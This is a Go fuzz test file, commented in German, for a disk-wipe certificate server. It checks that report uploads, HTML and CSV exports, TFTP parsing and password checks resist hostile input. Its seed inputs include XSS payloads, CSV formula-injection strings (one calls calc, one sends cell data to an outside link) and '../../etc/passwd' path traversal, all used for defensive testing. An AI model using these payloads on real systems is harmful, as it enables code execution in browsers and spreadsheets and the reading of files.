package fleet

import (
	"crypto/ed25519"
	"encoding/binary"
	"encoding/csv"
	"encoding/json"
	"fmt"
	"net/http/httptest"
	"path"
	"strings"
	"testing"
	"time"

	"github.com/flexit01/festplatten/internal/cert"
	"github.com/flexit01/festplatten/internal/csvsafe"
)

// FuzzReportBody: beliebige Daten an /v1/report (mit gültigem Melde-Schlüssel, der ja
// mitlesbar ist) dürfen die Zentrale nicht abstürzen lassen und nur gültig signierte
// Zertifikate mit sicherer ID speichern.
func FuzzReportBody(f *testing.F) {
	f.Add([]byte(`{}`))
	f.Add([]byte(`{"payload":{"certificate_id":"../../x"},"public_key":"00","signature":"00"}`))
	f.Add(fuzzSigned(f, "0badc0de-0000-4000-8000-000000000001", "Modell", "SN", "Kunde"))
	s, err := Open(f.TempDir())
	if err != nil {
		f.Fatal(err)
	}
	h := s.Handler()
	f.Fuzz(func(t *testing.T, body []byte) {
		req := httptest.NewRequest("POST", "/v1/report", strings.NewReader(string(body)))
		req.Header.Set("X-FPT-Token", s.ReportToken)
		rec := httptest.NewRecorder()
		h.ServeHTTP(rec, req)
		if rec.Code == 200 {
			if _, _, err := cert.VerifyBytes(body, ""); err != nil {
				t.Fatalf("ungültiges Zertifikat gespeichert: %v", err)
			}
		}
	})
}

// fuzzSigned signiert einen Payload mit festem Testschlüssel (ohne Dateien, schnell).
func fuzzSigned(tb testing.TB, id, model, serial, customer string) []byte {
	key := ed25519.NewKeyFromSeed(make([]byte, 32))
	p := cert.NewPayload("disk-wipe", "fpt", "test")
	p.CertificateID = id
	p.Device = &cert.DeviceSection{Model: model, Serial: serial, Size: 1e12}
	p.Standard, p.Result, p.Customer, p.AssetTag, p.Host, p.Operator = "NIST", "ERFOLGREICH", customer, serial, model, customer
	p.Computer = &cert.ComputerSection{Vendor: customer, Model: model, Serial: serial}
	env, err := cert.Sign(p, key)
	if err != nil {
		tb.Fatal(err)
	}
	b, err := json.Marshal(env)
	if err != nil {
		tb.Fatal(err)
	}
	return b
}

// FuzzStoredFieldsEscaped: Texte aus einem (gültig signierten, aber von irgendwem erzeugten)
// Zertifikat landen in Übersicht, Bericht, Etiketten und Zertifikatsseite – sie dürfen dort nie
// als HTML wirken (Schadcode im Browser der Zentrale-Betreiber).
func FuzzStoredFieldsEscaped(f *testing.F) {
	f.Add("Platte", "SN-1", "Kunde GmbH")
	f.Add(`<script>alert(1)</script>`, `"><img src=x onerror=alert(1)>`, `</textarea><svg onload=x>`)
	f.Add(`javascript:alert(1)`, `'onmouseover='x`, "a\x00b< ")
	f.Add(`=HYPERLINK("https://x.example/?"&A1,"Klick")`, "+cmd|' /C calc'!A0", "@SUM(1)")
	n := 0
	f.Fuzz(func(t *testing.T, model, serial, customer string) {
		n++
		s, err := Open(t.TempDir()) // je Lauf leer, sonst wachsen Übersicht und Bericht mit jedem Lauf
		if err != nil {
			t.Fatal(err)
		}
		h := s.Handler()
		id := fmt.Sprintf("%08x-0000-4000-8000-%012x", time.Now().Unix()&0xffffffff, n)
		body := fuzzSigned(t, id, model, serial, customer)
		req := httptest.NewRequest("POST", "/v1/report", strings.NewReader(string(body)))
		req.Header.Set("X-FPT-Token", s.ReportToken)
		rec := httptest.NewRecorder()
		h.ServeHTTP(rec, req)
		if rec.Code != 200 {
			if model == "Platte" {
				t.Fatalf("gültiges Zertifikat abgewiesen: %d %s", rec.Code, rec.Body.String())
			}
			return // z. B. ungültiges UTF-8 im JSON – abgewiesen ist in Ordnung
		}
		for _, p := range []string{"/", "/bericht.html", "/etiketten.html", "/zertifikat/" + id + ".html"} {
			r := httptest.NewRequest("GET", p, nil)
			r.Header.Set("X-FPT-Token", s.Token)
			w := httptest.NewRecorder()
			h.ServeHTTP(w, r)
			out := w.Body.String()
			for _, v := range []string{model, serial, customer} {
				if strings.ContainsAny(v, "<>\"'") && len(v) > 3 && strings.Contains(out, v) {
					t.Fatalf("%s: Feld %q erscheint unmaskiert im HTML", p, v)
				}
			}
			if strings.Contains(strings.ToLower(out), "<script>alert") {
				t.Fatalf("%s: eingeschleustes <script> im HTML", p)
			}
		}
		r := httptest.NewRequest("GET", "/export.csv", nil)
		r.Header.Set("X-FPT-Token", s.Token)
		w := httptest.NewRecorder()
		h.ServeHTTP(w, r)
		cr := csv.NewReader(strings.NewReader(strings.TrimPrefix(w.Body.String(), "\xef\xbb\xbf")))
		cr.Comma, cr.FieldsPerRecord = ';', -1
		rows, err := cr.ReadAll()
		if err != nil || len(rows) != 2 {
			t.Fatalf("CSV-Export unlesbar: %v (%d Zeilen)", err, len(rows))
		}
		for _, c := range rows[1] {
			if c != "" && strings.ContainsRune("=+-@\t\r", rune(c[0])) && csvsafe.Cell(c) != c {
				t.Fatalf("CSV-Zelle %q würde in Excel als Formel ausgeführt", c)
			}
		}
	})
}

// FuzzTFTPParse: TFTP-Anfragen kommen unauthentisiert aus dem Netz. Kein Absturz, kein Pfad
// außerhalb des Startbereichs, Blockgröße/Wartezeit immer im erlaubten Bereich.
func FuzzTFTPParse(f *testing.F) {
	rrq := func(parts ...string) []byte {
		b := []byte{0, tftpRRQ}
		for _, p := range parts {
			b = append(append(b, p...), 0)
		}
		return b
	}
	f.Add(rrq("bootx64.efi", "octet"))
	f.Add(rrq("../../etc/passwd", "octet", "blksize", "99999", "tsize", "0", "timeout", "0"))
	f.Add(rrq("grub\\..\\..\\x.0", "netascii", "blksize", "-5", "timeout", "300"))
	f.Add([]byte{0, 2, 'a', 0, 'o', 0})
	f.Add([]byte{0, 1})
	f.Fuzz(func(t *testing.T, req []byte) {
		var asked []string
		files := func(name string) ([]byte, bool) {
			asked = append(asked, name)
			if name == "bootx64.efi" || name == "grub/grub.cfg" {
				return []byte("data"), true
			}
			return nil, false
		}
		name, data, blk, timeout, oack, code, _ := tftpParse(req, files)
		for _, a := range asked {
			if strings.HasPrefix(a, "/") || a == ".." || strings.HasPrefix(a, "../") || strings.Contains(a, "/../") || strings.Contains(a, "\\") || path.Clean("/"+a) != "/"+a && a != "" {
				t.Fatalf("unsicherer Name an den Dateizugriff übergeben: %q", a)
			}
		}
		if code != 0 {
			if data != nil {
				t.Fatal("Fehlercode mit Daten")
			}
			return
		}
		if data == nil {
			if len(req) >= 4 {
				t.Fatalf("Anfrage %q weder beantwortet noch abgelehnt", req)
			}
			return
		}
		if blk < 8 || blk > 1468 || timeout < time.Second || timeout > 255*time.Second || len(oack)%2 != 0 {
			t.Fatalf("Optionen außerhalb des Bereichs: blk=%d timeout=%v oack=%v (name %q)", blk, timeout, oack, name)
		}
		if len(req) >= 2 && binary.BigEndian.Uint16(req) != tftpRRQ {
			t.Fatal("andere Anfrage als RRQ beantwortet")
		}
	})
}

func FuzzFortschritt(f *testing.F) {
	f.Add([]byte(`{"station":"PC","geraet":"/dev/sda","erledigt":5,"gesamt":10,"zustand":"laeuft"}`))
	f.Add([]byte(`{"station":"","geraet":"x","erledigt":-1}`))
	f.Fuzz(func(t *testing.T, b []byte) {
		var p Progress
		if json.Unmarshal(b, &p) != nil {
			return
		}
		if sanitizeProgress(&p) == nil {
			if p.Station == "" || p.Device == "" || p.Done < 0 || (p.Total > 0 && p.Done > p.Total) || len(p.Station) > 400 {
				t.Fatalf("ungültig angenommen: %+v", p)
			}
			if p.State != "laeuft" && p.State != "fertig" && p.State != "fehler" {
				t.Fatalf("Zustand %q", p.State)
			}
		}
	})
}

func FuzzGespeichertesKennwort(f *testing.F) {
	f.Add("argon2id$2$19456$1$c2FsdA$aGFzaA", "x")
	f.Add("argon2id$1$64$1$AA$AA", "y")
	f.Fuzz(func(t *testing.T, stored, pw string) {
		checkPassword(stored, pw) // darf nie abstürzen oder unbegrenzt Speicher holen
	})
}
